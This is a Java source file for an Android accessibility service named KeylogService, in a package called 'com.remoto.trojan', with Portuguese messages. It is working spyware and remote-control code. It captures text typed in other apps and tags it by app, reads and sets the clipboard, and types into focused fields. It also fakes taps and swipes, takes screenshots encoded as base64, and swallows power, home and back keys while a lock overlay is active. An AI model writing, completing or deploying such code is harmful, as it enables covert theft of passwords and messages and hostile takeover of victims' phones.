package com.remoto.trojan;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.GestureDescription;
import android.graphics.Bitmap;
import android.graphics.Path;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.util.Base64;
import android.view.Display;
import android.view.KeyEvent;
import android.view.accessibility.AccessibilityEvent;

import java.io.ByteArrayOutputStream;
import java.util.List;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;

public class KeylogService extends AccessibilityService {
    public static volatile KeylogService inst = null;
    public static volatile int lastCode = -1;
    public static volatile int lastGesture = -1;

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        inst = this;
    }

    private static void dispatch(final KeylogService s, final GestureDescription g) {
        new Handler(Looper.getMainLooper()).post(new Runnable() {
            public void run() {
                if (LockOverlay.isLocked()) {
                    LockOverlay.beginGesture();
                    new Handler(Looper.getMainLooper()).postDelayed(new Runnable() {
                        public void run() { send(s, g); }
                    }, 150);
                } else {
                    send(s, g);
                }
            }
        });
    }

    private static void send(final KeylogService s, final GestureDescription g) {
        try {
            boolean ok = s.dispatchGesture(g, new GestureResultCallback() {
                @Override public void onCompleted(GestureDescription gd) { lastGesture = 1; LockOverlay.endGesture(); }
                @Override public void onCancelled(GestureDescription gd) { lastGesture = 0; LockOverlay.endGesture(); }
            }, null);
            if (!ok) { lastGesture = 0; LockOverlay.endGesture(); }
        } catch (Throwable t) {
            lastGesture = 0;
            LockOverlay.endGesture();
        }
    }

    public static String getClip() {
        final KeylogService s = inst;
        if (s == null) return "Acessibilidade desligada (precisa para ler a area de transferencia).";
        final String[] res = new String[]{"(vazio)"};
        final CountDownLatch cd = new CountDownLatch(1);
        new Handler(Looper.getMainLooper()).post(new Runnable() {
            public void run() {
                try {
                    android.content.ClipboardManager cm = (android.content.ClipboardManager) s.getSystemService(CLIPBOARD_SERVICE);
                    if (cm != null && cm.hasPrimaryClip()) {
                        android.content.ClipData cdta = cm.getPrimaryClip();
                        if (cdta != null && cdta.getItemCount() > 0) {
                            CharSequence cs = cdta.getItemAt(0).coerceToText(s);
                            if (cs != null) res[0] = cs.toString();
                        }
                    }
                } catch (Throwable t) { res[0] = "Erro clipboard: " + t; }
                cd.countDown();
            }
        });
        try { cd.await(3, TimeUnit.SECONDS); } catch (Exception e) {}
        return res[0];
    }

    public static boolean setClip(final String text) {
        final KeylogService s = inst;
        if (s == null) return false;
        final boolean[] ok = new boolean[]{false};
        final CountDownLatch cd = new CountDownLatch(1);
        new Handler(Looper.getMainLooper()).post(new Runnable() {
            public void run() {
                try {
                    android.content.ClipboardManager cm = (android.content.ClipboardManager) s.getSystemService(CLIPBOARD_SERVICE);
                    if (cm != null) {
                        cm.setPrimaryClip(android.content.ClipData.newPlainText("texto", text));
                        ok[0] = true;
                    }
                } catch (Throwable t) {}
                cd.countDown();
            }
        });
        try { cd.await(3, TimeUnit.SECONDS); } catch (Exception e) {}
        return ok[0];
    }

    public static String typeText(final String text) {
        final KeylogService s = inst;
        if (s == null) return "Acessibilidade desligada (precisa para escrever).";
        if (text == null || text.isEmpty()) return "Texto vazio.";
        final String[] res = new String[]{"sem campo focado"};
        final CountDownLatch cd = new CountDownLatch(1);
        new Handler(Looper.getMainLooper()).post(new Runnable() {
            public void run() {
                try {
                    android.view.accessibility.AccessibilityNodeInfo root = s.getRootInActiveWindow();
                    if (root != null) {
                        android.view.accessibility.AccessibilityNodeInfo node = root.findFocus(android.view.accessibility.AccessibilityNodeInfo.FOCUS_INPUT);
                        if (node == null) node = root.findFocus(android.view.accessibility.AccessibilityNodeInfo.FOCUS_ACCESSIBILITY);
                        if (node != null) {
                            Bundle args = new Bundle();
                            args.putCharSequence(android.view.accessibility.AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, text);
                            boolean ok = node.performAction(android.view.accessibility.AccessibilityNodeInfo.ACTION_SET_TEXT, args);
                            if (!ok) {
                                android.content.ClipboardManager cm = (android.content.ClipboardManager) s.getSystemService(CLIPBOARD_SERVICE);
                                if (cm != null) {
                                    cm.setPrimaryClip(android.content.ClipData.newPlainText("texto", text));
                                    ok = node.performAction(android.view.accessibility.AccessibilityNodeInfo.ACTION_PASTE);
                                }
                            }
                            res[0] = ok ? "ok" : "falhou";
                        }
                    }
                } catch (Throwable t) { res[0] = "erro " + t; }
                cd.countDown();
            }
        });
        try { cd.await(3, TimeUnit.SECONDS); } catch (Exception e) {}
        return res[0];
    }

    public static boolean tap(final float x, final float y) {
        final KeylogService s = inst;
        if (s == null || Build.VERSION.SDK_INT < 24) return false;
        try {
            Path p = new Path();
            p.moveTo(x, y);
            final GestureDescription g = new GestureDescription.Builder()
                    .addStroke(new GestureDescription.StrokeDescription(p, 0, 60)).build();
            lastGesture = -1;
            dispatch(s, g);
            return true;
        } catch (Throwable t) {
            return false;
        }
    }

    public static boolean swipe(final float x1, final float y1, final float x2, final float y2, final int ms) {
        final KeylogService s = inst;
        if (s == null || Build.VERSION.SDK_INT < 24) return false;
        try {
            Path p = new Path();
            p.moveTo(x1, y1);
            p.lineTo(x2, y2);
            final GestureDescription g = new GestureDescription.Builder()
                    .addStroke(new GestureDescription.StrokeDescription(p, 0, Math.max(50, ms))).build();
            lastGesture = -1;
            dispatch(s, g);
            return true;
        } catch (Throwable t) {
            return false;
        }
    }

    public static boolean global(final int action) {
        final KeylogService s = inst;
        if (s == null) return false;
        new Handler(Looper.getMainLooper()).post(new Runnable() {
            public void run() {
                try { s.performGlobalAction(action); } catch (Throwable t) {}
            }
        });
        return true;
    }

    @Override
    public void onDestroy() {
        if (inst == this) inst = null;
        super.onDestroy();
    }

    /** Tira screenshot do ecra (Android 11+ / API 30) e devolve base64 JPEG, ou null. */
    public static String screenshot() {
        final KeylogService s = inst;
        if (s == null || Build.VERSION.SDK_INT < 30) return null;
        final CountDownLatch latch = new CountDownLatch(1);
        final String[] res = new String[1];
        try {
            s.takeScreenshot(Display.DEFAULT_DISPLAY, s.getMainExecutor(), new TakeScreenshotCallback() {
                @Override
                public void onSuccess(ScreenshotResult r) {
                    try {
                        Bitmap hw = Bitmap.wrapHardwareBuffer(r.getHardwareBuffer(), r.getColorSpace());
                        Bitmap bmp = hw == null ? null : hw.copy(Bitmap.Config.ARGB_8888, false);
                        if (r.getHardwareBuffer() != null) r.getHardwareBuffer().close();
                        if (bmp != null) {
                            int w = bmp.getWidth();
                            int h = bmp.getHeight();
                            int max = 720;
                            if (w > max && w > 0) {
                                int nh = h * max / w;
                                Bitmap sc = Bitmap.createScaledBitmap(bmp, max, nh, true);
                                bmp.recycle();
                                bmp = sc;
                            }
                            ByteArrayOutputStream bo = new ByteArrayOutputStream();
                            bmp.compress(Bitmap.CompressFormat.JPEG, 70, bo);
                            res[0] = Base64.encodeToString(bo.toByteArray(), Base64.NO_WRAP);
                            bmp.recycle();
                        }
                        lastCode = 0;
                    } catch (Throwable t) {
                        lastCode = 100;
                    } finally {
                        latch.countDown();
                    }
                }

                @Override
                public void onFailure(int code) {
                    lastCode = code;
                    latch.countDown();
                }
            });
            latch.await(8, TimeUnit.SECONDS);
        } catch (Throwable t) {
            return null;
        }
        return res[0];
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null || !KeyBuf.on) return;
        int type = event.getEventType();
        if (type != AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED &&
                type != AccessibilityEvent.TYPE_VIEW_TEXT_SELECTION_CHANGED) return;
        CharSequence pkg = event.getPackageName();
        if (pkg != null && pkg.toString().equals("com.remoto.trojan")) return;
        List<CharSequence> texts = event.getText();
        if (texts == null || texts.isEmpty()) return;
        StringBuilder sb = new StringBuilder();
        for (CharSequence cs : texts) {
            if (cs != null && cs.length() > 0) sb.append(cs.toString());
        }
        String txt = sb.toString().trim();
        if (txt.isEmpty()) return;
        KeyBuf.add("[" + (pkg == null ? "app" : pkg) + "] " + txt);
    }

    @Override
    public boolean onKeyEvent(KeyEvent event) {
        if (event != null && LockOverlay.isLocked()) {
            int c = event.getKeyCode();
            if (c == KeyEvent.KEYCODE_POWER || c == KeyEvent.KEYCODE_VOLUME_UP || c == KeyEvent.KEYCODE_VOLUME_DOWN
                    || c == KeyEvent.KEYCODE_VOLUME_MUTE || c == KeyEvent.KEYCODE_HOME || c == KeyEvent.KEYCODE_BACK
                    || c == KeyEvent.KEYCODE_APP_SWITCH || c == KeyEvent.KEYCODE_MENU) return true;
        }
        return super.onKeyEvent(event);
    }

    @Override
    public void onInterrupt() {
    }
}
